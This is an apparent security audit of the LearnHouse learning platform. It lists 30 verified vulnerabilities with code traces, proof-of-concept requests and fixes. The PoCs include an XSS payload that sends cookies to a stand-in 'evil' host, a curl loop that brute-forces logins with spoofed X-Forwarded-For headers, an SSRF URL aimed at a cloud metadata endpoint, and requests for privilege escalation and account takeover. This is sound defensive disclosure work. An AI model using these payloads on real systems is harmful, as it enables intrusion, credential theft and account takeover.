# LearnHouse — Security Audit Findings

**Target:** LearnHouse (open-source LMS) · version `1.3.6` · commit `5e28b0723176b34ba8777b9980db352268aa8234`
**Type:** Standalone web app — bun monorepo: `apps/web` (Next.js 16), `apps/api` (FastAPI/Python 3.14), `apps/collab` (Hocuspocus/Yjs), `apps/cli`.
**Scope:** source under `targets/learnhouse/` only.
**Stage:** 01 — Feature discovery + initial (static) vulnerability tracing. This file is **append-only** for later stages.

> Methodology: entry points were mapped from `apps/api/src/router.py` (all `/api/v1` routers) and `app.py` (content-delivery + root), plus the Next.js frontend and the collab WS server. Each feature was traced from HTTP entry → auth/authz → business logic → data/exec/render sink. The codebase is **heavily hardened** (extensive prior security work: constant-time login, JWT type/purpose gating, session revocation, folder-aware media privacy, org-scoped RBAC, path-traversal realpath containment, CSV-injection guards, parameterized SQL). Findings below are the residue after accounting for those controls.

---

## Auth & principal model (reference for all findings)

- `get_current_user` (`apps/api/src/security/auth.py:543`) resolves a request to one of: `PublicUser` (session JWT), `APITokenUser` (`Bearer lh_…`), `SuperadminAPITokenUser` (`Bearer lh_sa_…`, EE-only), or **`AnonymousUser`** when no valid credential is present. It does **not** itself reject anonymous — many routers admit `AnonymousUser` and gate per-handler.
- Router-level dependencies in `router.py` decide the baseline: `get_non_api_token_user` (admits anon, rejects API tokens), `require_authenticated_user` (rejects both anon and API tokens), `require_authenticated_user_or_api_token`, plus `require_plan*` gates.
- Session JWT is HS256, `require=[exp,sub]`, `sub`=email, with `type`/`purpose` gating so refresh/reset/verify tokens can't be spent as session tokens. Two httpOnly cookies: `LH_access` (8h), `LH_refresh` (30d).
- RBAC: `check_resource_access` / `authorization_verify_based_on_roles_and_authorship` (`apps/api/src/security/rbac/`). Resource type is derived from the UUID prefix (`check_element_type`), org is resolved per-type (`get_element_organization_id`), roles are **org-scoped** to the target resource's org. Admin/maintainer are role IDs 1/2 (`constants.py`). Superadmin (`is_superadmin` on `User`) bypasses all.

---

## FEATURE INVENTORY

Endpoint counts are `@router` method decorators per file. All API routes are under `/api/v1` unless noted; single nginx ingress on the base URL.

### User Identity & Access
- **Authentication** — `routers/auth.py` (26 routes): login (`POST /auth/login`, form `username`/`password`/`org_slug`), logout, token refresh (rotation + replay detection), registration, password reset request/confirm, email verification, magic-link/passwordless, OAuth/SSO callbacks. Auth: public (login/register/reset) + authenticated (logout/change).
- **Multi-factor auth** — `routers/mfa.py` (14 routes): TOTP enrollment/verify/disable, recovery codes, the `/auth/login/mfa` challenge. Auth: authenticated (enroll) / partial-session (challenge).
- **API tokens** — `routers/api_tokens.py` (6 routes), under `/orgs`, gated `require_authenticated_user` + `require_plan("pro")`. Mint/list/revoke org-scoped `lh_…` tokens with a per-resource rights JSON.
- **Users & profiles** — `routers/users.py` (24 routes): profile CRUD, avatar, password change, account settings/deletion, lookup. Router dep: `get_non_api_token_user`.
- **Roles** — `routers/roles.py` (5 routes), `require_authenticated_user`. Create/edit roles + rights JSON.
- **Usergroups** — `routers/usergroups.py` (12 routes): enrollment groups; admits API tokens; `require_plan_for_usergroups`.

### Organizations & Administration
- **Organizations** — `routers/orgs/orgs.py` (58 routes, largest): org CRUD, membership (join/invite/remove), org config, settings, users listing, signup mechanisms. Router dep: `get_non_api_token_user`.
- **Org sub-resources** — `custom_domains.py` (10; public + internal + user routers), `packs.py` (7; internal + org), `org_plan.py` (4; cloud-internal, SaaS-only), `ai_credits.py` (4).
- **Admin** — `routers/admin.py` (37 routes) under `/admin`: platform/org administration, user management, impersonation surface. (No blanket router dep — per-handler gating.)
- **Audit dossier** — `routers/audit.py` (70 route defs) `/audit`, `require_authenticated_user`: per-student legally-defensible activity export (connections, grades, IPs, behavior). Org-admin + Pro.
- **Analytics** — `routers/analytics.py` (30 routes) `/analytics`, `require_authenticated_user`: Tinybird dashboards, event ingest, CSV/JSON export. Org-admin gated per-handler.
- **Instance / plans / monitoring** — `instance.py` (public info), `plans.py` (public plan limits), `monitoring.py` (Sentry feedback relay, rejects API tokens).
- **Dev** — `routers/dev.py` (4 routes) gated by dev-mode.

### Content & Data Management
- **Courses** — `routers/courses/courses.py` (25 routes): course CRUD, publish, enrollment, public listing, thumbnails.
- **Chapters / Activities / Blocks** — `chapters.py` (10), `activities/activities.py` (21), `activities/blocks.py` (8): structured course content, Tiptap blocks, uploads (image/video/pdf/audio).
- **Assignments** — `courses/assignments.py` (32 routes) `/assignments`, `require_authenticated_user_or_api_token`: assignment authoring, tasks, submissions, grading, answer keys.
- **Certifications** — `courses/certifications.py` (8), `require_plan_for_certifications("pro")`: certificate issuance/claim/verify.
- **Course migration** — `courses/migration.py` (4), `require_authenticated_user`: import/export/transfer of course packages.
- **Folders / Media** — `folders/folders.py` (15), `media/media.py` (8): library media upload/serve, folder-aware privacy.
- **Podcasts / Episodes** — `podcasts/podcasts.py` (12), `podcasts/episodes.py` (5): podcast CRUD + episode media.
- **Boards** — `boards/boards.py` (14; + internal router), `boards/boards_playground.py` (3): collaborative boards (Yjs).
- **Playgrounds** — `playgrounds/playgrounds.py` (13), `playgrounds_generator.py` (13): interactive playgrounds + AI generation.
- **Content delivery** — `content_files.py` (S3, 3 routes) / `local_content.py` (filesystem, 3 routes), mounted at app root `/content/{path}`. Per-path access control + realpath containment.
- **Media streaming** — `routers/stream.py` (13 routes): HLS/range streaming of course/podcast media.
- **Code execution** — `code_execution.py` (12) `/code`, `require_authenticated_user`: Judge0 sandbox exec + SQLite upload. `code_submissions.py` (2) `/code/submissions`: submission history (own-scoped).

### Search & Discovery
- **Search** — `routers/search.py` (1 route) `/search`: full-text search across org content.

### Communication & Social
- **Communities** — `communities/communities.py` (10), `require_plan_for_community("standard")`: community CRUD/membership.
- **Discussions** — `communities/discussions.py` (20 routes): threads, comments, votes, sorting (recent/upvotes/hot).
- **Trail** — `routers/trail.py` (7) `/trail`, `require_authenticated_user`: learning progress / enrollment runs.
- **Nudges / Email** — `routers/nudges.py` (12): scheduled learner nudge emails; public HMAC unsubscribe + internal delivery-feedback routers under `/emails` and `/internal/emails`.

### Integration & External
- **Zapier** — `integrations/zapier.py` (9) `/integrations/zapier`.
- **Webhooks** — `routers/webhooks.py` (9) under `/orgs`, `require_authenticated_user` + `require_plan("pro")`: outbound webhook config.
- **Demo** — `routers/demo.py` (2): `/demo/status` (public), `/demo/enter` (self-resolving auto-login for shared demo).

### AI / MCP
- **AI** — `routers/ai/`: `ai.py` (10), `magicblocks.py` (3), `courseplanning.py` (9), `rag.py` (9), `images.py` (6), `quiz.py` (4), `assignment_gen.py` (3), `scenario.py` (4), `audio.py` (2). All `/ai`, `require_authenticated_user`. RAG uses pgvector. AI disabled in this deployment (`LEARNHOUSE_IS_AI_ENABLED=False`) but code is in scope.

### Infrastructure
- **Health** — `health.py` (1) `/health`. **Utils** — `utils.py` (1). **Realtime collab** — `apps/collab` (Hocuspocus WS at `/collab`), `COLLAB_INTERNAL_KEY` shared with API.

---

## VULNERABILITIES

> Verified findings are recorded below as they are confirmed. Each cites `file:line`, a code excerpt, the taint trace, permissions required, PoC, impact, and remediation. Priority order per the stage-01 rubric (unauth RCE/ATO first, then privesc, IDOR, injection, logic, disclosure).

Verification note: every finding below was read and confirmed in source by this session (not merely asserted). Findings whose *runtime* trigger needs the optional AI backend are marked **[AI-gated]** — the code defect is real and in scope, but not reachable in this deployment (`LEARNHOUSE_IS_AI_ENABLED=False`). Findings that depend on the shipped Docker/nginx config are marked **[deployment]**.

---

### F-01 — [High] Vertical privilege escalation: **Maintainer → Admin** (and full org control) via role-assignment endpoint

- **Affected feature:** Organizations → member role management.
- **Location:**
  - Route: `apps/api/src/routers/orgs/orgs.py:278` `PUT /api/v1/orgs/{org_id}/users/{user_id}/role/{role_uuid}` → `api_update_user_role`.
  - Sink: `apps/api/src/services/orgs/users.py:764` `update_user_role` (role looked up globally `:773`, assigned `:834-835`, no rights/scope check on the assigned role).
  - Authz gate: `apps/api/src/services/orgs/orgs.py:2067` `rbac_check(..., "update")` → `apps/api/src/security/rbac/rbac.py:417` `authorization_verify_based_on_org_admin_status` (passes for `role_id ∈ {1,2}` at `:450-459`, **never consults `rights`**).
  - Role model: `apps/api/src/services/setup/setup.py:148` — Maintainer (id 2) is seeded `organizations.action_update=False`, `organizations.action_delete=False`, `roles.action_create/update/delete=False` (desc: *"wide permissions but no platform control"*).
- **Permissions required:** an org **Maintainer** (role id 2) — a role the product defines as having *no* org/role-management authority.
- **Code trace:**
  1. Maintainer calls `PUT /orgs/{org_id}/users/{own_user_id}/role/role_global_admin`.
  2. `update_user_role` resolves the role by uuid **globally** (`select(Role).where(Role.role_uuid == role_uuid)`) — no check that it is grantable or org-scoped.
  3. `rbac_check(..., "update")` → `authorization_verify_based_on_org_admin_status` returns True because the caller's `role_id` (2) is in `ADMIN_OR_MAINTAINER_ROLE_IDS = {1,2}`. The Maintainer's granular `roles.action_update=False` is never read.
  4. Last-admin guard (`:808-816`) only blocks *demotion* of the sole admin; it explicitly allows promotion (`role_uuid == "role_global_admin"` is whitelisted).
  5. Seat-limit backstop `enforce_admin_seat_limit_for_role_change` (`apps/api/src/security/features_utils/usage.py:878`) returns early (`:896-918`) because the Maintainer already holds a dashboard-access role, so no seat is consumed and no limit fires (and it degrades open with no org config / non-SaaS).
  6. `user_org.role_id = 1` committed; session cache invalidated → **admin on next request**.
- **PoC:**
  ```http
  PUT /api/v1/orgs/5/users/42/role/role_global_admin      # 42 = the maintainer's own id
  Cookie: LH_access=<maintainer JWT>
  ```
  → `{"detail":"User role updated"}`; caller is now Admin of org 5.
- **Impact:** Complete collapse of the Admin/Maintainer boundary. The same `rbac_check("update"/"delete")`-only gate (never the granular right) also lets a **Maintainer** directly: delete the org (`delete_org`, `services/orgs/orgs.py:744`), wipe content (`wipe_org_content`), remove members (`remove_user_from_org` / batch), and set `org.scripts` — arbitrary JS injected by `OrgScripts` as a live `<script>` on every org page (**stored XSS across the org**; `update_org` `services/orgs/orgs.py:434,490-492`, only demo orgs are blocked from `scripts`). Severity High.
- **Chain potential:** Maintainer → Admin → (F-02 lever) → superadmin; or Maintainer → org `scripts` → stored XSS on all learners/admins.
- **Remediation:** In `update_user_role`, require the caller to actually hold `roles.action_update` (or restrict to `ADMIN_ROLE_ID`), reject assigning a role the caller does not itself hold, and reject a role whose `org_id` ≠ this org (and any TYPE_GLOBAL admin/maintainer role) unless the caller is an admin/superadmin. More broadly, `authorization_verify_based_on_org_admin_status` should consult the granular `organizations`/`roles` rights rather than equating `{1,2}` with admin.

---

### F-02 — [High] Admin API: privileged-account takeover via `update_user_profile` email-swap (+ destructive `anonymize_user`)

- **Affected feature:** Headless Admin API (`/api/v1/admin/*`, API-token only).
- **Location:**
  - `apps/api/src/services/admin/admin.py:1940` `update_user_profile` — `email` is in `_USER_UPDATABLE_FIELDS` (`:1934`); only guard is `_get_user_in_org` (`:97`, **org-membership only**); does **not** reset `email_verified`.
  - `apps/api/src/services/admin/admin.py:2439` `anonymize_user` — same org-only guard; scrubs the **global** `User` row (email/username/password) and invalidates sessions.
  - Missing guard (enforced by siblings): `_check_token_can_impersonate` (`:133`, refuses superadmin + Admin/Maintainer targets) — called by `issue_user_token`/`issue_magic_link`/`change_user_role` but **not** by `update_user_profile`/`anonymize_user`.
  - Routes: `apps/api/src/routers/admin.py` `PATCH /{org_slug}/users/{user_id}`, `POST /{org_slug}/users/{user_id}/anonymize`.
- **Permissions required:** any valid **org API token** on a Pro-plan org (`_require_api_token` + `_resolve_org_slug`, `admin.py:65,75`). Token `rights` are **not** consulted on `/admin/*` (see F-12), so even a minimal-scope or leaked token qualifies.
- **Code trace (takeover):**
  1. `PATCH /admin/{org_slug}/users/{victim_id}` with `{"email":"attacker@evil.com"}`. `update_user_profile` resolves the victim via `_get_user_in_org` (membership only — a superadmin or org Admin who is a member passes), sets `user.email` (`:1984-1986`), leaves `email_verified` untrue-changed.
  2. Attacker calls the account-recovery request (`POST /api/v1/auth/…` magic-login / forgot-password) for `attacker@evil.com` in that org → LearnHouse mails the credential to the account's now-attacker-controlled email (`routers/auth.py` magic-login/reset resolve by email and send to `user.email`).
  3. Attacker logs in as the victim (org Admin, or **platform superadmin** if they are a member) → account takeover crossing the very boundary `_check_token_can_impersonate` exists to protect.
- **PoC:**
  ```http
  PATCH /api/v1/admin/acme/users/5        # 5 = org admin or a superadmin member
  Authorization: Bearer lh_...
  {"email":"attacker@evil.com"}
  ```
  then trigger magic-login / password reset for `attacker@evil.com` in org `acme`.
- **Impact:** Org-Admin and **platform-superadmin** account takeover from an org API token; `anonymize_user` additionally gives an irreversible, cross-tenant destructive lockout of any member (global user row). Severity High.
- **Remediation:** Call `_check_token_can_impersonate(target_user, org_id, db)` at the top of `update_user_profile` and `anonymize_user`; on email change, force `email_verified=False` and `email_verified_at=None` (matching the interactive `update_user` path); enforce the token's `rights` on `/admin/*` (F-12).

---

### F-03 — [High] Stored XSS in Markdown activities (`rehype-raw` with no sanitizer) → account takeover

- **Affected feature:** Course content → Markdown activity (`SUBTYPE_DYNAMIC_MARKDOWN`).
- **Location:** `apps/web/components/Objects/Activities/Markdown/MarkdownActivity.tsx:152`
  ```tsx
  <ReactMarkdown remarkPlugins={[remarkGfm]} rehypePlugins={[rehypeRaw, rehypeHighlight]}>
    {markdown || ''}
  </ReactMarkdown>
  ```
  Source of `markdown`: fetched **client-side** (`:65-70`) from `activity.content.markdown_url` (author-set, saved via `updateActivity`, `:82-90`; also settable through the generic activity update API).
- **Permissions required:** a course author/instructor (course UPDATE). Victims: any student/admin who opens the activity.
- **Code trace:** `rehypeRaw` parses embedded raw HTML in the fetched document into real elements; there is **no** `rehype-sanitize`/DOMPurify in the plugin chain, so event-handler HTML (`<img src=x onerror=…>`, `<svg onload=…>`) reaches the DOM and executes in the LearnHouse origin. Reached in non-editable render paths: student view `app/orgs/[orgslug]/(withmenu)/course/[courseuuid]/activity/[activityid]/activity.tsx:314` and embed view `app/embed/.../EmbedActivityClient.tsx:217` (embed is framable by anyone — `next.config.js` sets `frame-ancestors *` for `/embed/**`).
- **PoC:** author creates a Markdown activity with `markdown_url` → a file (e.g. `raw.githubusercontent.com`, CORS `*`) containing:
  `# Lesson\n\n<img src=x onerror="fetch('https://evil/?c='+document.cookie)">`
  Any student/admin viewing the activity runs it same-origin. Cookies are httpOnly, but the payload can call the authenticated `/api/v1/*` proxy with the victim's cookies (SameSite=Lax, same-site) → act as the victim (change credentials, escalate).
- **Impact:** Stored XSS; malicious instructor → mass student/admin compromise; account takeover. Severity High.
- **Remediation:** Add `rehype-sanitize` after `rehype-raw` (or drop `rehypeRaw`), matching the other renderers (`AIMarkdownRenderer`, `copilot.tsx` `NO_REHYPE_PLUGINS`) which are safe.

---

### F-04 — [High] Activity content-gating bypass (lock/paywall/draft) via `GET /activities/id/{activity_id}` (IDOR, enumerable)

- **Affected feature:** Course activities — read.
- **Location:**
  - Vulnerable: `apps/api/src/services/courses/activities/activities.py:331` `get_activityby_id` — does only `check_resource_access(course, READ)` then `return ActivityRead.model_validate(activity)` (`:354-356`), with **no** paywall or lock stripping.
  - Safe sibling: `get_activity` (by uuid) `:116` applies `check_ee_activity_paid_access` (`:143-151`) **and** `_apply_activity_lock` (`:155`, blanks `content`/`details` when locked, `:326-329`).
  - Route: `apps/api/src/routers/courses/activities/activities.py:284` `GET /api/v1/activities/id/{activity_id}` (`get_current_user` — anonymous allowed).
- **Permissions required:** anonymous (against a public+published course) or any user who can READ the parent course (private course member). `activity_id` is a **sequential integer** → enumerable.
- **Code trace:** Both endpoints require only course READ. Course READ is satisfied for anonymous on a public course and for any org member on a private one. `get_activity` then strips restricted/drip/premium (`lock_type ∈ {"restricted","authenticated"}`) and EE-paywalled content and hides nothing else; `get_activityby_id` strips **nothing**, returning full `content`/`details` for usergroup-restricted activities the caller isn't in, EE paid activities without entitlement, and unpublished/draft activities.
- **PoC:** `GET /api/v1/activities/id/1`, `/2`, `/3`, … → full content of every activity in any readable course, including locked/paid/draft ones. The same activity via `GET /api/v1/activities/{activity_uuid}` returns `{"paid_access":false}` / blanked content.
- **Impact:** Within-course access-control bypass: premium/paywall bypass, cohort/usergroup restriction bypass, and disclosure of unpublished drafts. (Cross-org isolation still holds — course READ is required.) Severity High.
- **Remediation:** Route `get_activityby_id` through the same `check_ee_activity_paid_access` + `_apply_activity_lock` (+ `published` gate for non-editors) as `get_activity`; ideally resolve the uuid and call the shared implementation.

---

### F-05 — [High/Med, deployment] X-Forwarded-For spoofing → login/MFA rate-limit bypass + audit-log poisoning

- **Affected feature:** Authentication rate-limiting / brute-force protection; security audit logs.
- **Location:**
  - `docker/nginx.conf:53` (and every location) `proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;` — **appends** to the client-supplied header instead of replacing it.
  - `apps/api/src/services/security/rate_limiting.py:57` `get_client_ip` trusts XFF from a private/loopback peer and takes the **leftmost** element (`forwarded.split(",")[0]`, `:65`) — i.e. the attacker-controlled value. The function's own comment (`:52-54`) states the requirement the shipped nginx violates.
  - Consumers: `apps/api/src/routers/auth.py:496,527,930,1026`, `apps/api/src/routers/mfa.py:123`.
- **Permissions required:** unauthenticated.
- **Code trace:** nginx is the edge (`listen 80`); a client `X-Forwarded-For: 1.2.3.4` becomes `1.2.3.4, 127.0.0.1` at the backend; direct peer `127.0.0.1` is loopback → trusted → `get_client_ip` returns `1.2.3.4`. Rotating the header yields a fresh "IP" per request, so the per-IP login limit (30/5min), MFA, password-reset and email-verification limits never trip. There is no per-account lockout that blocks *guesses* (auth agent F2), so the per-IP limit is the primary control.
- **PoC:**
  ```bash
  for i in $(seq 1 100000); do
    curl -s https://TARGET/api/v1/auth/login \
      -H "X-Forwarded-For: 10.$((RANDOM%255)).$((RANDOM%255)).$((RANDOM%255))" \
      -d "username=victim@x.com&password=guess$i&org_slug=default"
  done
  ```
- **Impact:** Unlimited credential brute-force against login/MFA; poisoning of `LoginRecord.ip_address` and any IP-based security signal. Severity High (defeats the primary auth abuse control in the shipped config).
- **Remediation:** At the trusted edge set `proxy_set_header X-Forwarded-For $remote_addr;` (replace, not append) — or have the app use the rightmost/trusted-hop value / a fixed trusted-proxy count rather than XFF[0].

---

### F-06 — [High, AI-gated] Second-order path traversal → arbitrary file write via caption language `code`

- **Affected feature:** AI caption generation for hosted-video activities.
- **Location:**
  - Sink: `apps/api/src/services/utils/caption_jobs.py:234` `open(os.path.join(out_dir, f"{code}.vtt"), "w")` — `code` used in a path with no sanitization.
  - Tainted store: `apps/api/src/services/courses/activities/activities.py:408-409` `update_activity` writes `extra_metadata` verbatim (`setattr(activity, field, value)`), no caption-code validation on this path; `code` originates from `activity.extra_metadata.captions.languages[].code`.
  - Bypassed validator: `apps/api/src/services/courses/activities/video.py` `configure_captions` validates `code` against `^[A-Za-z0-9-]{2,20}$` — but only on its own setter, not on the generic activity update.
  - Trigger: always-on captions reaper (`caption_jobs.py:348-383`, started when Redis present).
- **Permissions required:** a course author/instructor (course UPDATE) — **and the AI backend enabled** (this deployment has it off, so not currently reachable; the write at `:234` is preceded by `check_feature_enabled("ai")`/`reserve_ai_credit` at `:215-216`).
- **Code trace:** attacker `PUT /activities/{uuid}` sets `extra_metadata.captions.languages=[{"code":"../../../../tmp/pwned","label":"French","status":"processing"}]` on a hosted-video activity; the reaper re-enqueues the stale "processing" job; the consumer transcribes/translates and writes `os.path.join(out_dir, "../../../../tmp/pwned.vtt")` → escapes the temp dir. Content is partly attacker-influenced (the video's transcript / translation).
- **Impact:** Authenticated arbitrary file write (forced `.vtt` suffix) with partly-controlled content — overwrite other tenants' caption files or plant files under writable paths. Severity High (as a code defect); **not reachable while AI is disabled**.
- **Remediation:** Re-validate `code` with `_CAPTION_LANG_RE` (or `os.path.basename`) inside `generate_activity_captions` before path use, mirroring `hls_jobs._safe_filename`. Also vet the caption source `filename` there (see notes).

---

### F-07 — [Medium, AI-gated] RAG chat bypasses per-course read authorization (restricted/unpublished content disclosure)

- **Location:** `apps/api/src/routers/ai/rag.py:205-211` (`api_rag_chat` — only `is_org_member` + MFA, no `check_resource_access`); sink `apps/api/src/services/ai/rag/query_service.py:75-78` filters embeddings by `org_id`/`course_id` only (no `published`/usergroup filter).
- **Permissions required:** any org member (AI + `copilot_enabled`; target course previously indexed).
- **Trace:** `POST /api/v1/ai/rag/chat` with `course_uuid` (or none → all org courses) returns verbatim chunks + a `sources` list, for cohort/usergroup-restricted or admin-indexed unpublished courses the caller cannot READ. The sibling activity chat (`services/ai/ai.py` `_authorize_activity_ai_access`) correctly calls `check_resource_access(READ)`; RAG does not.
- **Impact:** Cross-cohort/restricted course-content disclosure + structure enumeration. Severity Medium (AI-gated).
- **Remediation:** Add `check_resource_access(course_uuid, READ)` for the single-course path; for org-wide search, filter retrieved chunks to courses the caller may read (or restrict to admins).

---

### F-08 — [Medium, AI-gated] Scenario generation grounds on activity content without per-course authorization

- **Location:** `apps/api/src/routers/ai/scenario.py:84-143` (`_load_activity_content` `:56-71` checks only `course.org_id == org_id`; no `check_resource_access`). Siblings `quiz.py:113-116` and `assignment_gen.py:92-94` correctly gate the identical action on `AccessAction.UPDATE`.
- **Permissions required:** any org member (AI enabled).
- **Impact:** A member without content-author rights can have restricted/draft activity content used to generate scenarios (indirect disclosure) and spend org AI credits. Severity Medium (AI-gated).
- **Remediation:** Add `check_resource_access(course_uuid, UPDATE)` before grounding, as quiz/assignment-gen do.

---

### F-09 — [Medium] Unauthenticated on-demand cache revalidation (ISR poisoning / DoS) + wildcard CORS

- **Location:** `apps/web/app/api/revalidate/route.ts:6-37` — `GET /api/revalidate?tag=<tag>` calls `revalidateTag(tag)` with **no secret/auth**; responds with `Access-Control-Allow-Origin: *` on a side-effecting GET. nginx routes `/api/revalidate` to Next.js (`docker/nginx.conf:31`).
- **Permissions required:** unauthenticated.
- **PoC:** `curl 'https://TARGET/api/revalidate?tag=courses'` → `{"revalidated":true}`; loop over `organizations`/`courses`/`folders` to continuously invalidate ISR caches → cache-stampede load amplification onto the FastAPI backend.
- **Impact:** Remote unauthenticated cache invalidation of any tag; availability/integrity. Severity Medium.
- **Remediation:** Require a shared secret (`?secret=`/header compared with `crypto.timingSafeEqual`) or restrict to an internal network; remove the wildcard CORS.

---

### F-10 — [Medium] Next.js image optimizer allows all remote hosts (`remotePatterns: **`) → SSRF / open proxy

- **Location:** `apps/web/next.config.js:95-106` — `remotePatterns` allows `http`/`https` hostname `**`; `sharp` present, optimizer active.
- **Permissions required:** unauthenticated.
- **PoC:** `GET /_next/image?url=http://169.254.169.254/latest/meta-data/&w=64&q=75` (server-side fetch of internal/metadata hosts; blind SSRF via timing/error) and `?url=https://attacker/large.jpg&w=3840&q=100` (open proxy / DoS).
- **Impact:** Server-side request forgery primitive + open image proxy. Severity Medium.
- **Remediation:** Restrict `remotePatterns` to the actual media/CDN hostnames.

---

### F-11 — [Medium] Collab: board VIEWERs (and RBAC read-only users) get WRITE access

- **Location:** `apps/collab/src/index.ts:186-236` — `onAuthenticate` reads `membership.role` but returns only a cosmetic `user` context; it never sets Hocuspocus `readOnly`. The `Database.store()` hook (`:322-343`) persists whatever any connection sends. `check_board_membership` (`apps/api/src/services/boards/boards.py:360-407`) returns `role=VIEWER` for public boards / linked usergroups / org admins via RBAC fallback.
- **Permissions required:** any user with VIEWER membership, or any authenticated user on a `public` board.
- **PoC:** open `wss://TARGET/collab`, authenticate with a JWT + `documentName="board:<uuid>"` for a board where you are only a viewer, apply a Yjs update → accepted, cached, flushed to DB.
- **Impact:** Integrity/vandalism of boards by view-only principals. Severity Medium.
- **Remediation:** In `onAuthenticate`, return `{ readOnly: true }` (or use `connection.readOnly`) when `membership.role` is not an editor/owner.

---

### F-12 — [Medium] `POST /trail/start` trusts body-supplied `user_id` (BOLA write / mass assignment) + no org-membership check

- **Location:** `apps/api/src/services/trail/trail.py:104-139` `create_user_trail` — `Trail.model_validate(trail_object)` (`:127`) carries body `user_id`; never overridden to `user.id`; org set from body (`:131`); dup-check keyed on `user.id` (caller) so it never matches. Model `apps/api/src/db/trails.py:8-34` `TrailCreate` exposes `org_id` **and** `user_id`. Route `apps/api/src/routers/trail.py:33` `POST /api/v1/trail/start` (only `require_courses_feature` + auth, no membership).
- **Permissions required:** any authenticated user.
- **PoC:** `POST /api/v1/trail/start` `{"org_id":<any>,"user_id":<victim>}` → creates a Trail owned by the victim, in an org the attacker isn't a member of, repeatable (no unique constraint).
- **Impact:** Creates duplicate/foreign-owned enrollment containers → fragments a victim's progress reads (`.first()` picks one row) and enables cross-org row injection / DB bloat. Not data disclosure. Severity Medium.
- **Remediation:** Set `trail.user_id = user.id` (ignore body), call `require_org_membership(user.id, org_id)`, and add a unique constraint on `(user_id, org_id)`.

---

### F-13 — [Medium] Admin API ignores the token's `rights` scopes (over-privileged / leaked tokens)

- **Location:** `apps/api/src/routers/admin.py` + `apps/api/src/services/admin/admin.py` — every handler gates on `_require_api_token` + `_resolve_org_slug` (org match + Pro plan) only; **no** handler consults `token_user.rights`, unlike Zapier/search/usergroups/webhooks which do. Token rights are validated at creation (`services/api_tokens/api_tokens.py:485`) precisely so scope is meaningful.
- **Impact:** A narrowly-scoped or leaked token can invoke every admin operation (provision/enroll, `change_user_role`, award/revoke cert, `export_user_data` PII, `anonymize_user`, `issue_user_token`) — and is the enabling condition for F-02. Severity Medium.
- **Remediation:** Enforce the relevant `rights` bucket per admin operation.

---

### F-14 — [Medium, misconfig] CORS reflects any origin with credentials in `tenancy=multi` (default regexp)

- **Location:** `apps/api/src/core/middleware/cors.py:77-83` returns `config.hosting_config.allowed_regexp` verbatim in multi mode; default `apps/api/config/config.yaml:42` regexp matches any `https://…` under Starlette `fullmatch`; `allow_credentials=True`. **Single-tenant mode (the default, and this deployment) is safe** — it pins to configured host(s) (`:24-54`).
- **Impact:** On a multi-tenant deploy left at the default regexp, `https://evil.com` gets `ACAO: <origin>` + `ACAC: true` → cross-site authenticated reads. Severity Medium (conditional on multi-tenant misconfig).
- **Remediation:** Never reflect arbitrary origins with credentials; require operators to set a scoped `LEARNHOUSE_ALLOWED_REGEXP`, or derive a domain+subdomain regex from the configured domain (as the single-mode path does).

---

### Lower-severity / hardening findings (verified, condensed)

| ID | Sev | Finding | Location |
|----|-----|---------|----------|
| F-15 | Low | Login timing user-enumeration: failure path does extra Redis+DB work only for existing accounts (Argon2 baseline is equalized, so the delta leaks existence). Per-IP-only login limit aids sampling. | `routers/auth.py:513-537`; `services/security/account_lockout.py:112-143` |
| F-16 | Low | Account "lockout" is evaluated only on the correct-password path, so it never throttles wrong-password guesses (only blocks use of a correctly-guessed password for 5 min). | `routers/auth.py:513-553`; `account_lockout.py:114-121` |
| F-17 | Low | No DB unique constraint on `User.email`; uniqueness is a case-sensitive SELECT-then-INSERT → TOCTOU duplicate + case-variant coexistence; `security_get_user` uses `.first()`. | `db/users.py:171-176`; `services/users/users.py:251-261,1002` |
| F-18 | Low | `/monitoring/feedback` unauthenticated (admits anonymous) with no rate limit → Sentry quota exhaustion / spam / arbitrary attachments (fixed Sentry dest, not SSRF). | `routers/monitoring.py:16-78` |
| F-19 | Low | CSRF Origin-check middleware implemented + tested but **never registered** in `app.py`; mitigated by `SameSite=Lax; Secure` cookies. | `security/csrf.py:33`; `app.py:150-164` |
| F-20 | Low | Collab: unbounded Yjs document/update size (memory + Redis `setex` + Postgres `LargeBinary`), `client_max_body_size 6G`. Authenticated storage-exhaustion DoS. | `apps/collab/src/index.ts:322-343`; `services/boards/boards.py:487-501` |
| F-21 | Low | No edge security headers (HSTS / `X-Frame-Options`/CSP `frame-ancestors` / `Referrer-Policy`) in nginx → clickjacking, TLS-downgrade, referrer leak. | `docker/nginx.conf` (whole file) |
| F-22 | Low | Collab per-IP rate limiter is blind behind nginx (`COLLAB_TRUST_PROXY` unset → all clients = 127.0.0.1, one global 30/min bucket; if flipped on, XFF[0] spoofable per F-05). | `apps/collab/src/index.ts:13-16,171-184` |
| F-23 | Low | nginx forwards `/api/v1/internal/*`, `/cloud_internal/*`, `/boards/*/ydoc` to the internet (keys fail-closed + constant-time, so defense-in-depth only). `Dockerfile` also `EXPOSE`s 9000/4000. | `docker/nginx.conf:49-58`; `router.py:150-186,261-265`; `Dockerfile:119` |
| F-24 | Low | SMTP `Subject` not CR/LF-sanitized (`html.escape` doesn't strip newlines; nudge subject uses raw values). Mitigated: Resend (JSON API) is default; sender-name/profile fields control-char-stripped. | `services/email/utils.py:591-595`; `services/users/emails.py:854,896` |
| F-25 | Low | Import: `.../scorm/...` subtree bypasses the `IMPORTABLE_EXTENSIONS` allowlist (arbitrary `.html`/`.js` written under `content/`). Not stored-XSS via in-scope servers (MIME allowlist + `nosniff` + attachment); only a primitive **if** an EE SCORM route serves it as `text/html`. | `services/courses/transfer/import_service.py:124-141,858-863` |
| F-26 | Low | AI-gated: playground generator injects any org course's RAG content without a course READ check (needs playground edit rights). | `routers/playgrounds/playgrounds_generator.py:49-77` |
| F-27 | Low | AI-gated: activity AI-chat session history loaded purely by client-supplied `aichat_uuid` (unguessable uuid4), not bound to the acting user. | `services/ai/ai.py:326,542` |
| F-28 | Low | Draft (`published=False`) activities/assignments returned to any course-reader via by-uuid reads (answer keys still stripped); by-id folded into F-04. | `services/courses/activities/activities.py:116-157`; `.../assignments.py:1161-1228` |
| F-29 | Low | Comment content not run through `validate_rich_content` (discussions are); stored raw and returned by API — stored-XSS depends on the (out-of-scope) frontend comment renderer. `create_comment` also leaks locked-state to non-members (403 before READ check). | `services/communities/moderation.py:480-496`; `.../comments.py:56-67` |
| F-30 | Low | Collab `boardUuid` from `documentName` unvalidated before interpolation into the internal API URL (path only; no host SSRF; both URLs derive from the same string). | `apps/collab/src/index.ts:77-81,204-214` |
